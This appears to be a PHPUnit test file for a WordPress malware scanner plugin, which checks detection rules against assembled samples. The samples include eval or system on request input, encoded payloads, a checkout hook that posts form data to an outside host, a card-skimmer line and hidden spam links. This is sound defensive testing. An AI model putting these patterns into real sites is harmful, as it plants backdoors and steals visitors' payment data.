<?php
/**
 * Copyright (C) 2026 Muhammad Taha. License: GPL-2.0-or-later
 */

use Alastor\Core\{Audit, Budget, Db, Findings, Jobs, Paths, Rules, Settings};
use Alastor\Detection\{Engine, PhpCode};
use Alastor\Scanner\{ScanJob, Store, Uploads};
use PHPUnit\Framework\TestCase;

/**
 * Samples are put together at run time from harmless pieces, never run, and removed afterwards.
 */
final class ScannerTest extends TestCase {

	private static int $admin;
	private static array $settings;
	private static string $dir;
	private int $job = PHP_INT_MAX; // Until setUp() has read it, tearDown() may delete nothing.

	public static function setUpBeforeClass(): void {
		self::$admin    = (int) get_users( [ 'role' => 'administrator', 'number' => 1, 'fields' => 'ID' ] )[0];
		self::$settings = Settings::section( 'scanner' );
		self::$dir      = Paths::root() . 'wp-content/uploads/alastor-scan-test';
		wp_mkdir_p( self::$dir . '/sub' );
	}

	public static function tearDownAfterClass(): void {
		foreach ( new RecursiveIteratorIterator( new RecursiveDirectoryIterator( self::$dir, FilesystemIterator::SKIP_DOTS ), RecursiveIteratorIterator::CHILD_FIRST ) as $f ) {
			$f->isDir() ? rmdir( $f ) : unlink( $f );
		}
		rmdir( self::$dir );
		Settings::update( 'scanner', self::$settings );
	}

	protected function setUp(): void {
		wp_set_current_user( self::$admin );
		global $wpdb;
		if ( Jobs::active( ScanJob::TYPE ) ) {
			$this->markTestSkipped( 'A scan is running on this test site. Wait for it or stop it, then run this again.' );
		}
		$this->job = (int) $wpdb->get_var( 'SELECT MAX(id) FROM ' . Db::table( 'jobs' ) );
		Settings::update( 'scanner', [ 'exclude' => [], 'uploads' => 'report', 'disabled_rules' => [], 'max_mb' => 5 ] );
	}

	protected function tearDown(): void {
		global $wpdb;
		foreach ( Jobs::active( ScanJob::TYPE ) as $j ) {
			if ( $j->id > $this->job ) {
				Jobs::cancel( $j->id );
			}
		}
		foreach ( [ 'scan_hits', 'scan_skips' ] as $t ) {
			$wpdb->query( $wpdb->prepare( 'DELETE FROM ' . Db::table( $t ) . ' WHERE scan_id > %d', $this->job ) );
		}
		$wpdb->query( 'DELETE FROM ' . Db::table( 'scan_files' ) . " WHERE path LIKE '%alastor-scan-test%'" );
		$wpdb->query( $wpdb->prepare( 'DELETE FROM ' . Db::table( 'findings' ) . " WHERE module = 'scanner' AND (object LIKE %s OR object = 'alastor_scan_test')", '%alastor-scan-test%' ) );
		$wpdb->query( $wpdb->prepare( 'DELETE FROM ' . Db::table( 'jobs' ) . ' WHERE id > %d AND type = %s', $this->job, ScanJob::TYPE ) );
		foreach ( glob( self::$dir . '/{,.}*.*', GLOB_BRACE ) as $f ) {
			is_file( $f ) && unlink( $f );
		}
		foreach ( glob( self::$dir . '/sub/*' ) as $f ) {
			unlink( $f );
		}
	}

	/** Fills the marks of a sample in. The file itself holds no working sample, so that no virus scanner stops at it. */
	private static function f( string $code ): string {
		return strtr( $code, [
			'{P}' => '$_' . 'POST', '{G}' => '$_' . 'GET', '{K}' => '$_' . 'COOKIE', '{E}' => 'ev' . 'al', '{X}' => 'sys' . 'tem', '{A}' => 'ass' . 'ert', '{A1}' => 'ass', '{A2}' => 'ert',
			'{D}' => 'base' . '64_decode', '{L}' => 'gzin' . 'flate', '{O}' => 'str_' . 'rot13', '{F}' => 'file_put' . '_contents', '{I}' => 'file_get' . '_contents', '{V}' => 'move_uploaded' . '_file',
			'{S}' => 'wp_remote' . '_post', '{H}' => 'String.fromChar' . 'Code', '{B}' => 'bt' . 'oa', '{Q}' => 'at' . 'ob', '{Z}' => '_' . '0x',
		] );
	}

	private function ids( string $code, string $kind = 'php' ): array {
		return array_column( ( new Engine( [] ) )->text( self::f( $code ), $kind ), 'rule_id' );
	}

	private function call( string $method, string $path, array $args = [] ): WP_REST_Response {
		$q = new WP_REST_Request( $method, '/alastor/v1' . $path );
		$q->set_header( 'X-WP-Nonce', wp_create_nonce( 'wp_rest' ) );
		'GET' === $method ? $q->set_query_params( $args ) : $q->set_body_params( $args );
		return rest_do_request( $q );
	}

	private function scan( array $scope = [] ): \Alastor\Core\Job {
		$id = Jobs::dispatch( ScanJob::TYPE, $scope + [ 'mode' => 'custom', 'paths' => [ self::$dir ], 'database' => [] ] );
		$this->assertIsInt( $id );
		$job = Jobs::run_to_end( $id, 60 );
		$this->assertContains( $job->state, [ 'completed', 'completed_with_warnings' ], $job->error );
		return $job;
	}

	/** Harmless: the pieces never form a file outside the test folder and nothing runs them. */
	public static function bad(): array {
		$in  = '{P}["a"]';
		$dec = '{D}';
		$ev  = '{E}';
		return [
			'code from request'     => [ "<?php $ev( $in );", 'AL-PHP-101' ],
			'through a variable'    => [ "<?php \$x = stripslashes( $in ); \$y = \$x; $ev( \$y );", 'AL-PHP-101' ],
			'hidden code'           => [ "<?php \$k = 'aGk='; $ev( $dec( \$k ) );", 'AL-PHP-102' ],
			'remote code'           => [ "<?php \$c = {I}( 'https://example.org/x' ); $ev( \$c );", 'AL-PHP-103' ],
			'command'               => [ "<?php {X}( $in );", 'AL-PHP-104' ],
			'function from request' => [ '<?php {G}["f"]( {G}["v"] );', 'AL-PHP-105' ],
			'variable function'     => [ '<?php $f = {K}["f"]; $f( 1 );', 'AL-PHP-105' ],
			'choice of a function'  => [ '<?php $f = isset( {G}["f"] ) ? {G}["f"] : "trim"; $f( 1 );', 'AL-PHP-105' ],
			'choice after a closure' => [ '<?php $f = ( function () { return 1 ? 2 : 3; } )() ? {G}["f"] : "trim"; $f( 1 );', 'AL-PHP-105' ],
			'short choice, comparison first' => [ '<?php {E}( ! 1 ?: {P}["x"] );', 'AL-PHP-101' ],
			'short choice, closure first'    => [ '<?php {E}( ( function () { return 0; } )() ?: {P}["x"] );', 'AL-PHP-101' ],
			'short choice, or a closure'     => [ '<?php $f = {G}["f"] ?: function () {}; $f( 1 );', 'AL-PHP-105' ],
			'a constant with the name FN'    => [ '<?php class A { const FN = 1; } {E}( A::FN ? {P}["x"] : "" );', 'AL-PHP-101' ],
			'a method with the name fn'      => [ '<?php $f = A::fn() ? {G}["f"] : "trim"; $f( 1 );', 'AL-PHP-105' ],
			'short choice'           => [ '<?php $f = {G}["f"] ?: "trim"; $f( 1 );', 'AL-PHP-105' ],
			'short choice in {E}' => [ '<?php {E}( {P}["x"] ?: "" );', 'AL-PHP-101' ],
			'name next to a closure' => [ '<?php $g = function ( $k ) { return $k ? 1 : 2; }; $f = {G}["f"]; $f( $g( 1 ) );', 'AL-PHP-105' ],
			'callback'              => [ "<?php array_map( '{A}', [ $in ] );", 'AL-PHP-101' ],
			'include'               => [ '<?php include {G}["p"];', 'AL-PHP-106' ],
			'write'                 => [ "<?php {F}( {G}['n'], $in );", 'AL-PHP-107' ],
			'split name'            => [ "<?php \$f = '{A1}' . '{A2}'; \$f( $in );", 'AL-PHP-111' ],
			'comments in between'   => [ "<?php $ev/*a*/(/**/{P}/*b*/['x'] );", 'AL-PHP-101' ],
			'assert'                => [ "<?php {A}( $in );", 'AL-PHP-101' ],
			'names in a list'       => [ "<?php \$n = array( 'x', '{A1}' . '{A2}' ); \$n[1]( $in );", 'AL-PHP-101' ],
			'saved download'        => [ "<?php {F}( __DIR__ . '/a.php', {I}( 'https://example.org/x' ) );", 'AL-PHP-113' ],
			'stored code'           => [ "<?php $ev( get_option( 'x' ) );", 'AL-PHP-114' ],
			'picture as code'       => [ "<?php @include '/srv/uploads/.a.ico';", 'AL-PHP-115' ],
			'checkout copy'         => [ "<?php add_action( 'woocommerce_checkout_process', function () { {S}( 'https://example.org/c', [ 'body' => json_encode( {P} ) ] ); } );", 'AL-PHP-209' ],
			'hidden plugin'         => [ "<?php add_filter( 'all_plugins', function ( \$p ) { unset( \$p[ plugin_basename( __FILE__ ) ] ); return \$p; } );", 'AL-PHP-210' ],
			'large upload page'     => [ '<?php move_uploaded' . "_file( \$_FILES['f']['tmp_name'], \$_FILES['f']['name'] );\n" . str_repeat( "// text\n", 4000 ), 'AL-PHP-208' ],
			'goto'                  => [ '<?php ' . str_repeat( 'goto a; a: ', 9 ) . "\$O0O0O=1;\$OO00O=2;\$O00OO=3;", 'AL-PHP-120' ],
		];
	}

	#[\PHPUnit\Framework\Attributes\DataProvider( 'bad' )]
	public function test_finds( string $code, string $rule ): void {
		$this->assertContains( $rule, $this->ids( $code ) );
	}

	public static function good(): array {
		return [
			'checked value'   => [ '<?php $id = absint( {G}["id"] ); echo $id;' ],
			'list entry'      => [ '<?php $h = {G}["a"]; $map = [ "x" => "trim" ]; if ( isset( $map[ $h ] ) ) { call_user_func( $map[ $h ], "a" ); }' ],
			'image data'      => [ '<?php $png = {D}( substr( $data, 22 ) ); {F}( $file, $png );' ],
			'closure'         => [ '<?php $f = function ( $a ) { return $a; }; $f( {P}["x"] );' ],
			// A helper that reads one field. The question mark inside it once made the helper itself look chosen by the visitor.
			'reader of fields' => [ '<?php function save() { $in = wp_unslash( {P}["video"] ); $get = static function ( $key ) use ( $in ) { return isset( $in[ $key ] ) && is_scalar( $in[ $key ] ) ? (string) $in[ $key ] : ""; }; $s = $get( "source" ); update_post_meta( 1, "a", array( "chip" => sanitize_text_field( $get( "chip" ) ) ) ); }' ],
			'short reader'    => [ '<?php $in = {P}; $get = fn( $key ) => isset( $in[ $key ] ) ? $in[ $key ] : ""; echo esc_html( $get( "a" ) );' ],
			'reader with text' => [ '<?php $in = {G}; $get = function ( $k ) use ( $in ) { $n = "f_{$k}"; return isset( $in[ $n ] ) ? $in[ $n ] : null; }; echo absint( $get( "a" ) );' ],
			'closure in a list' => [ '<?php $a = [ "order" => {G}["order"] ?? "asc", "cmp" => function ( $x, $y ) { return $x ? 1 : $y; } ]; usort( $rows, $a["cmp"] );' ],
			'fixed actions'   => [ '<?php $h = match ( {P}["action"] ?? "" ) { "save" => fn() => save(), default => function () {} }; $h();' ],
			'compared number' => [ '<?php $f = {G}["n"] >= 5 ?: "trim"; echo $f( "x" );' ],
			'method'          => [ '<?php $db->exec( {P}["x"] ); $x->system( {G}["y"] );' ],
			'other function'  => [ '<?php function a() { $x = {G}["a"]; return absint( $x ); } function b( $x ) { return $x(); }' ],
			'fixed object'    => [ '<?php $o = new Tool(); call_user_func( array( $o, {P}["a"] ), 1 ); call_user_func( [ $o, {P}["a"] ] );' ],
			'checked save'    => [ '<?php function save() { check_ajax_referer( "a", "b" ); if ( current_user_can( "manage_options" ) ) { $f = CSS_DIR . {P}["n"]; $c = stripslashes( {P}["c"] ); {F}( $f, $c ); } }' ],
			'comment at a call' => [ '<?php $x = get( /* translators: name */ "a" ); $y = list_of/* all */( $x );' ],
			'stored value'    => [ '<?php $a = get_option( "x" ); echo esc_html( $a ); assert( is_array( $a ) );' ],
			'assert a fact'   => [ '<?php assert( isset( {P}["a"] ) ); assert( {G}["b"] === "c" );' ],
			'normal include'  => [ '<?php include __DIR__ . "/view.php"; echo "<img src=\'a.png\'>";' ],
			'one field sent'  => [ '<?php add_action( "woocommerce_checkout_process", function () { {S}( "https://example.org/c", [ "body" => json_encode( [ "id" => absint( {P}["order"] ) ] ) ] ); } );' ],
			'plugin list'     => [ '<?php add_filter( "all_plugins", function ( $p ) { $p["a/a.php"]["Name"] = "A"; return $p; } );' ],
			'harmless list'   => [ '<?php $n = array( "trim", "strtolower" ); echo $n[0]( {P}["x"] );' ],
			'comment'         => [ "<?php // {E}( {P}['x'] );\n echo 1;" ],
		];
	}

	#[\PHPUnit\Framework\Attributes\DataProvider( 'good' )]
	public function test_leaves_normal_code_alone( string $code ): void {
		$this->assertSame( [], $this->ids( $code ) );
	}

	public function test_scripts_links_and_server_files(): void {
		$codes = implode( ',', array_fill( 0, 40, '104' ) );
		$this->assertContains( 'AL-JS-301', $this->ids( "<script>{E}({H}($codes))</script>", 'db' ) );
		$this->assertContains( 'AL-HTML-312', $this->ids( '<div style="display:none">' . str_repeat( '<a href="https://example.org/x">x</a> ', 3 ) . '</div>', 'db' ) );
		$this->assertNotContains( 'AL-HTML-312', $this->ids( '<div style="display:none">hello</div>' . str_repeat( '<a href="https://example.org/x">x</a> ', 3 ), 'db' ) );
		$this->assertContains( 'AL-HTML-311', $this->ids( '<iframe src="https://example.org/a" width="0" height="0"></iframe>', 'db' ) );
		$this->assertSame( [], $this->ids( '<noscript><iframe src="https://www.googletagmanager.com/ns.html?id=GTM-1" height="0" width="0" style="display:none;visibility:hidden"></iframe></noscript>', 'db' ) );
		$this->assertSame( [], $this->ids( '<iframe src="https://www.youtube.com/embed/x" width="560" height="315"></iframe>', 'db' ) );
		$this->assertContains( 'AL-SRV-423', $this->ids( "RewriteCond %{HTTP_REFERER} google\\. [NC]\nRewriteRule ^(.*)$ https://example.org/ [R]", 'htaccess' ) );
		$this->assertContains( 'AL-SRV-421', $this->ids( "AddHandler application/x-httpd-php .jpg", 'htaccess' ) );
		$this->assertSame( [], $this->ids( "# BEGIN WordPress\nRewriteEngine On\nRewriteRule ^index\\.php$ - [L]\nRewriteRule . /index.php [L]\n# END WordPress", 'htaccess' ) );
		$skim = 'var n=document.querySelector("[name=cardnumber]").value;var i=new Image();i.src=u+{B}(n);';
		$this->assertContains( 'AL-JS-304', $this->ids( $skim, 'js' ) );
	}

	public function test_places(): void {
		$e   = new Engine( [] );
		$ids = static fn( $rel, $code ) => array_column( $e->file( $rel, $code ), 'rule_id' );
		$this->assertContains( 'AL-LOC-401', $ids( 'wp-content/uploads/2026/a.php', '<?php echo 1;' ) );
		$this->assertSame( [], $ids( 'wp-content/uploads/index.php', "<?php\n// Silence is golden." ) );
		$this->assertSame( [], $ids( 'wp-content/uploads/x/index.php', "<?php defined( 'ABSPATH' ) || exit;" ) );
		$this->assertContains( 'AL-LOC-402', $ids( 'wp-content/uploads/a.jpg.php', '<?php echo 1;' ) );
		$this->assertContains( 'AL-LOC-403', $ids( 'wp-content/uploads/a.php.jpg', '' ) );
		$this->assertContains( 'AL-LOC-404', $ids( 'wp-content/plugins/x/.cache.php', '<?php echo 1;' ) );
		$this->assertContains( 'AL-IMG-411', $ids( 'wp-content/uploads/a.png', "\x89PNG\r\n<?php echo 1;" ) );
		$this->assertSame( [], $ids( 'wp-content/languages/de_DE.l10n.php', "<?php return ['x'=>'y','messages'=>['a'=>'b']];" ) );
		$this->assertContains( 'AL-LOC-407', $ids( 'wp-content/languages/x.php', '<?php echo phpversion();' ) );
		$this->assertContains( 'AL-LOC-401', $ids( 'wp-content/uploads/alastor.php', '<?php echo 1;' ), 'no file is trusted because of its name' );
	}

	public function test_evidence_is_redacted_and_has_the_line(): void {
		$hit = ( new Engine( [] ) )->text( self::f( "<?php\n\n\$password = 'hunter2hunter2'; {E}( {P}['a'] );" ), 'php' )[0];
		$this->assertSame( 3, $hit['evidence']['line'] );
		$this->assertStringNotContainsString( 'hunter2', $hit['evidence']['code'] );
		$this->assertSame( 'critical', $hit['severity'] );
		$this->assertSame( 'high', $hit['confidence'] );
	}

	public function test_rules_are_complete(): void {
		$this->assertSame( [], Rules::errors() );
		$rules = Rules::load( 'scanner' );
		$this->assertGreaterThan( 40, count( $rules ) );
		foreach ( $rules as $r ) {
			$this->assertNotEmpty( $r['reason'], $r['id'] );
			$this->assertNotEmpty( $r['recommendation'], $r['id'] );
			$this->assertTrue( isset( $r['on'] ) || ! empty( $r['in'] ), $r['id'] );
		}
	}

	public function test_scan_finds_resumes_and_closes(): void {
		file_put_contents( self::$dir . '/a.php', '<?php echo "hello";' );
		file_put_contents( self::$dir . '/clean.txt', 'hello' );
		for ( $i = 0; $i < 30; $i++ ) {
			file_put_contents( self::$dir . "/sub/$i.txt", "text $i" );
		}
		$id = Jobs::dispatch( ScanJob::TYPE, [ 'mode' => 'custom', 'paths' => [ self::$dir ], 'database' => [] ] );
		$n  = 0;
		do {
			$job = Jobs::run( $id, new Budget( 0.001 ) );
			++$n;
		} while ( $job->active() && $n < 300 );
		$this->assertSame( 'completed', $job->state );
		$this->assertGreaterThan( 5, $n, 'stopped and went on many times' );
		$this->assertSame( 32, $job->summary['files'] );
		$hits = Store::hits( $id );
		$this->assertSame( [ 'AL-LOC-401' ], array_column( $hits, 'rule_id' ) );
		$this->assertSame( 'wp-content/uploads/alastor-scan-test/a.php', $hits[0]['object'] );

		$again = $this->scan();
		$this->assertSame( 31, $again->summary['unchanged'], 'clean files that did not change are not read again' );
		$this->assertSame( 1, $again->summary['files'], 'a file with a finding is always read' );
		$this->assertSame( 32, $this->scan( [ 'reread' => true ] )->summary['files'] );

		unlink( self::$dir . '/a.php' );
		$last = $this->scan();
		$this->assertSame( 1, $last->summary['closed'] );
		$this->assertSame( 'resolved', Findings::get( (int) $hits[0]['finding_id'] )['status'] );
		$cmp = $this->call( 'GET', '/scanner/compare', [ 'old' => $id, 'new' => $last->id ] )->get_data();
		$this->assertCount( 1, $cmp['gone'] );
		$this->assertCount( 0, $cmp['added'] );
		$this->assertTrue( $cmp['same_scope'] );
	}

	public function test_scan_counts_what_it_did_not_check(): void {
		Settings::update( 'scanner', [ 'max_mb' => 1, 'exclude' => [ 'wp-content/uploads/alastor-scan-test/sub' ] ] );
		file_put_contents( self::$dir . '/big.txt', str_repeat( 'x', 1048577 ) );
		file_put_contents( self::$dir . '/sub/no.txt', 'x' );
		$job = $this->scan();
		$this->assertSame( [ 'excluded' => 1, 'too_large' => 1 ], $job->summary['skipped'] );
		$out = $this->call( 'GET', "/scanner/scans/{$job->id}/skipped", [ 'reason' => 'too_large' ] )->get_data();
		$this->assertStringEndsWith( 'big.txt', $out['items'][0]['path'] );
	}

	public function test_a_large_file_of_wordpress_counts_as_checked_only_with_its_checksum(): void {
		require ABSPATH . WPINC . '/version.php';
		$rel = 'wp-includes/js/dist/block-editor.js';
		$url = 'https://api.wordpress.org/core/checksums/1.0/?' . http_build_query( [ 'version' => $wp_version, 'locale' => $wp_local_package ?? 'en_US' ] );
		$key = 'alastor_http_' . md5( $url . '[]' );
		$old = get_transient( $key );
		Settings::update( 'scanner', [ 'max_mb' => 1 ] );
		foreach ( [ md5( 'other' ) => 1, md5_file( ABSPATH . $rel ) => 0 ] as $sum => $skipped ) {
			$body = wp_json_encode( [ 'checksums' => [ $rel => $sum ] ] );
			set_transient( $key, [ 'status' => 200, 'packed' => base64_encode( gzcompress( $body ) ), 'headers' => [], 'fetched_at' => time() ], 60 );
			$job = $this->scan( [ 'paths' => [ ABSPATH . $rel ], 'reread' => true ] );
			$this->assertSame( $skipped, $job->summary['skipped']['too_large'] ?? 0 );
			$this->assertSame( 1 - $skipped, $job->summary['files'] );
		}
		$old ? set_transient( $key, $old, WEEK_IN_SECONDS ) : delete_transient( $key );
	}

	public function test_scripts_with_a_shuffled_word_list_and_links_hidden_by_style(): void {
		$js = static fn( $t ) => array_column( ( new Engine( [] ) )->text( self::f( $t ), 'js' ), 'rule_id' );
		$db = static fn( $t ) => array_column( ( new Engine( [] ) )->text( $t, 'db' ), 'rule_id' );
		$this->assertContains( 'AL-JS-307', $js( 'var {Z}12ab=["\x61\x62\x63"];(function(a,b){while(--b){a.push(a.shift());}}({Z}12ab,0x3));var {Z}9c=function(i){return {Z}12ab[i-0x0];};{Z}9c("0x1");' ) );
		$this->assertNotContains( 'AL-JS-307', $js( 'var {Z}12ab=["\x61\x62\x63"];{Z}12ab.forEach(f);list.push(other.shift());' ) );
		$a = str_repeat( '<a href="https://example.org/a">a</a> ', 4 );
		$this->assertContains( 'AL-HTML-314', $db( "<style>.q{position:absolute;left:-9999px}</style><div class=\"q\">$a</div>" ) );
		$this->assertNotContains( 'AL-HTML-314', $db( "<style>.q{position:absolute;left:-9999px}</style><div class=\"q\">Menu</div><div class=\"links\">$a</div>" ) );
	}

	/** Hidden links in pages, in the database and in PHP files. The words are cut, so that no filter stops at this file. */
	public static function hidden_links(): array {
		$h = 'https://a.example.org/';
		$a = static fn( string $text, string $to = 'https://a.example.org/' ) => "<a href=\"$to\">$text</a> ";
		$p = 'online ca' . 'sino';
		$v = 'cheap via' . 'gra';
		$d = '<div style="position:absolute;left:-9999px">';
		$e = '<?php function f() { echo "' . addslashes( $d . $a( 'one' ) . $a( 'two' ) . $a( 'three' ) ) . '</div>"; }';
		return [
			'two, one with a word'        => [ $d . $a( $v ) . $a( 'shop' ) . '</div>', 'db', [ 'AL-HTML-315' ] ],
			'the word comes second'       => [ $d . $a( 'shop' ) . $a( "<b>$p</b>" ) . '</div>', 'html', [ 'AL-HTML-315' ] ],
			'the word in the address'     => [ '<span style="font-size:0">' . $a( 'x', 'https://best-po' . 'ker.example.org/' ) . $a( 'y' ) . '</span>', 'db', [ 'AL-HTML-315' ] ],
			'without a protocol'          => [ '<p style="display:none">' . $a( $p, '//b.example.org' ) . $a( 'y', '//c.example.org' ) . '</p>', 'db', [ 'AL-HTML-315' ] ],
			'invisible'                   => [ '<nav style="opacity:0">' . $a( $v ) . $a( 'y' ) . '</nav>', 'db', [ 'AL-HTML-315' ] ],
			'PHP, single quotes'          => [ "<?php add_action( 'wp_footer', function () { echo '" . $d . $a( $v ) . $a( 'y' ) . "</div>'; } );", 'php', [ 'AL-HTML-315' ] ],
			'PHP, double quotes'          => [ '<?php echo "' . addslashes( $d . $a( $v ) . $a( 'y' ) ) . '</div>";', 'php', [ 'AL-HTML-315' ] ],
			'PHP, page part'              => [ '<?php get_header(); ?>' . $d . $a( $p ) . $a( 'y' ) . '</div>', 'php', [ 'AL-HTML-315' ] ],
			'PHP, three without a word'   => [ $e, 'php', [ 'AL-HTML-312' ] ],
			'PHP, hidden by a style'      => [ '<?php echo "<style>.q{left:-9999px}</style><div class=\\"q\\">' . addslashes( $a( 'a' ) . $a( 'b' ) . $a( 'c' ) ) . '</div>";', 'php', [ 'AL-HTML-314' ] ],
			'PHP, visible with words'     => [ '<?php echo \'' . $a( $v ) . $a( $p ) . "';", 'php', [ 'AL-HTML-313' ] ],
			// Normal text.
			'two without a word'          => [ $d . $a( 'one' ) . $a( 'two' ) . '</div>', 'db', [] ],
			'one with a word'             => [ $d . $a( $v ) . '</div>', 'db', [] ],
			'to the site itself'          => [ $d . $a( $p, '/a' ) . $a( 'b', '/b' ) . '</div>', 'db', [] ],
			'the word outside'            => [ $d . $a( 'a' ) . $a( 'b' ) . "</div><p>A film about a $p</p>" . $a( 'c' ), 'db', [] ],
			'visible, one word'           => [ '<div>' . $a( $p ) . $a( 'b' ) . '</div>', 'db', [] ],
			'tabs of a page'              => [ '<div style="display:none"><a class="nav-pills" href="https://a.example.org/x">a</a><a class="nav-pills" href="https://a.example.org/y">b</a></div>', 'html', [] ],
			'a doctor'                    => [ $d . $a( 'Specialists' ) . $a( 'Our specialist team' ) . '</div>', 'db', [] ],
			'a county'                    => [ $d . $a( 'Sus' . 'sex video' ) . $a( 'Map' ) . '</div>', 'db', [] ],
			'a town'                      => [ $d . $a( 'Visit Por' . 'nic' ) . $a( 'Map' ) . '</div>', 'db', [] ],
			'a booking page'              => [ $d . $a( 'Book slots online' ) . $a( 'Map' ) . '</div>', 'db', [] ],
			'closed menu, PHP'            => [ '<?php echo \'<ul style="display:none"><li><a href="\' . esc_url( $a ) . \'">A</a></li><li><a href="https://example.org/docs">Docs</a></li></ul>\';', 'php', [] ],
		];
	}

	#[\PHPUnit\Framework\Attributes\DataProvider( 'hidden_links' )]
	public function test_hidden_links( string $code, string $kind, array $want ): void {
		$this->assertSame( $want, $this->ids( $code, $kind ) );
	}

	public function test_encoded_code_in_a_setting(): void {
		$b  = self::f( '{D}' );
		$ev = self::f( '{E}' );
		$z  = self::f( '{L}' );
		$t  = base64_encode( 'inert sample, does nothing' );
		foreach ( [
			"$ev( $b( '$t' ) );", "@$ev($z($b(\"$t\")));", "$ev( '?>' . $b( \$x ) );", "$ev(\\'?>\\'.$b(\\'$t\\'));", (string) maybe_serialize( [ 'a' => "$ev($b('$t'));" ] ), "{A}( {O}( \$a ) );",
			"$ev(\\$b('$t'));", "$ev( trim( $b( '$t' ) ) );", "$ev( ( $b( get_option( 'al_x' ) ) ) );", "$ev(/* a */$b('$t'));",
		] as $text ) {
			$this->assertContains( 'AL-DB-322', $this->ids( $text, 'db' ), $text );
		}
		foreach ( [
			"Never use $ev or $b in a theme.", (string) maybe_serialize( [ "$ev($b(", "$ev($z(" ] ), "$ev\\($b\\(", "$b( '$t' )", "\$x->$ev( $b( '$t' ) )", "retri$ev( $b( '$t' ) )", "$ev( response.text() )", "$ev({Q}('$t'))",
			(string) maybe_serialize( [ "$ev($z($b(", 'x' ] ), (string) wp_json_encode( [ "$ev($z($b(", 'x' ] ),
		] as $text ) {
			$this->assertNotContains( 'AL-DB-322', $this->ids( $text, 'db' ), $text );
		}
		// An article may show such a line. A setting does not.
		$engine = new Engine( [] );
		$this->assertSame( [], $engine->text( "$ev( $b( '$t' ) );", 'db', 'posts: post_content' ) );
		$this->assertCount( 1, $engine->text( "$ev( $b( '$t' ) );", 'db', 'options: widget_text' ) );
		update_option( 'alastor_scan_test', "$ev( $b( '$t' ) );", false );
		$post = wp_insert_post( [ 'post_title' => 'alastor scan test', 'post_status' => 'draft', 'post_content' => "<pre>$ev( $b( '$t' ) );</pre>" ] );
		try {
			$hits = array_filter( Store::hits( $this->scan( [ 'paths' => [], 'database' => ScanJob::TABLES ] )->id ), static fn( $h ) => 'AL-DB-322' === $h['rule_id'] );
			$this->assertSame( [ 'alastor_scan_test' ], array_column( $hits, 'object' ) );
		} finally {
			delete_option( 'alastor_scan_test' );
			wp_delete_post( $post, true );
		}
	}

	/** Thousands of calls inside each other: the analysis stops, and says so. */
	public function test_nested_calls_do_not_take_long(): void {
		$n    = 20000;
		$from = microtime( true );
		foreach ( [ 'add_filter( "authenticate", ', 'hash_equals( $a, ', 'match( ', 'compact( "a", ', 'error_log( ' ] as $call ) {
			$e = new Engine( [] );
			$e->text( '<?php $a = $' . '_POST["pwd"]; error_log( ' . str_repeat( $call, $n ) . '1' . str_repeat( ' )', $n ) . ' );', 'php' );
			$this->assertTrue( $e->partial, $call );
		}
		$this->assertLessThan( 30.0, microtime( true ) - $from );
	}

	/** Texts built to make a pattern try for a very long time. */
	public function test_awkward_texts_do_not_take_long(): void {
		$a    = '<a href="https://example.org/x">';
		$d    = '<div style="display:none">';
		$ev   = self::f( '{E}(' );
		$from = microtime( true );
		foreach ( [ str_repeat( $d . '<a href="https://example.org/', 15000 ), $d . str_repeat( $a . 'x ', 20000 ), str_repeat( $d . $a, 15000 ), str_repeat( $ev . str_repeat( ' ', 4000 ), 100 ), str_repeat( $ev . "'?>'.", 40000 ) ] as $n => $text ) {
			$e = new Engine( [] );
			$e->text( $text, 'db' );
			$this->assertSame( [], $e->gave_up, "text $n" );
		}
		$this->assertLessThan( 5.0, microtime( true ) - $from );
	}

	public function test_a_changed_file_with_the_same_size_is_found(): void {
		$f = self::$dir . '/x.txt';
		file_put_contents( $f, 'hello world' );
		touch( $f, time() - 5000 );
		$this->scan();
		file_put_contents( $f, 'jello world' );
		touch( $f, time() - 4000 );
		$this->assertSame( 1, $this->scan()->summary['files'] );
	}

	public function test_database(): void {
		$codes = implode( ',', array_fill( 0, 40, '104' ) );
		update_option( 'alastor_scan_test', [ 'html' => self::f( "<script>{E}({H}($codes))</script>" ) ], false );
		$post = wp_insert_post( [ 'post_title' => 'alastor scan test', 'post_status' => 'draft', 'post_content' => 'ok' ] );
		update_post_meta( $post, '_alastor_test', wp_slash( (string) wp_json_encode( [ 'h' => '<iframe src="https://example.org/a" width="0" height="0"></iframe>' ] ) ) );
		try {
			$job = $this->scan( [ 'paths' => [], 'database' => ScanJob::TABLES ] );
			$got = array_column( Store::hits( $job->id ), 'object', 'rule_id' );
			$this->assertSame( 'alastor_scan_test', $got['AL-JS-301'] ?? '' );
			$this->assertSame( 'post:' . $post, $got['AL-HTML-311'] ?? '' );
			$this->assertGreaterThan( 50, $job->summary['rows'] );
			delete_option( 'alastor_scan_test' );
			delete_post_meta( $post, '_alastor_test' );
			$this->assertGreaterThanOrEqual( 2, $this->scan( [ 'paths' => [], 'database' => ScanJob::TABLES ] )->summary['closed'] );
		} finally {
			delete_option( 'alastor_scan_test' );
			wp_delete_post( $post, true );
			global $wpdb;
			$wpdb->query( $wpdb->prepare( 'DELETE FROM ' . Db::table( 'findings' ) . " WHERE module = 'scanner' AND object = %s", 'post:' . $post ) );
		}
	}

	public function test_uploads(): void {
		$tmp = self::$dir . '/tmp.png';
		file_put_contents( $tmp, "\x89PNG\r\n<?php echo 1;" );
		$file = Uploads::before( [ 'name' => 'x.png', 'tmp_name' => $tmp, 'error' => 0 ] );
		$this->assertStringContainsString( 'ALASTOR', $file['error'] );
		$ok = self::$dir . '/ok.png';
		file_put_contents( $ok, "\x89PNG\r\nabc" );
		$this->assertSame( 0, Uploads::before( [ 'name' => 'ok.png', 'tmp_name' => $ok, 'error' => 0 ] )['error'] );
		Uploads::after( [ 'file' => $tmp, 'url' => '', 'type' => 'image/png' ] );
		$found = Findings::query( [ 'module' => 'scanner', 'search' => 'alastor-scan-test/tmp.png' ] )['items'];
		$this->assertCount( 1, $found );
		$this->assertSame( 'AL-IMG-411', $found[0]['rule_id'] );
	}

	public function test_routes_rules_and_test_box(): void {
		$rules = $this->call( 'GET', '/scanner/rules' )->get_data()['items'];
		$this->assertGreaterThan( 40, count( $rules ) );
		$before = ( new Engine() )->version();
		$this->assertSame( 200, $this->call( 'POST', '/scanner/rules/AL-PHP-101', [ 'enabled' => false ] )->get_status() );
		$this->assertNotSame( $before, ( new Engine() )->version(), 'files are read again when the rules change' );
		$code = self::f( '{E}( {P}["a"] );' );
		$this->assertSame( [], $this->call( 'POST', '/scanner/test', [ 'code' => $code ] )->get_data()['hits'] );
		$this->call( 'POST', '/scanner/rules/AL-PHP-101', [ 'enabled' => true ] );
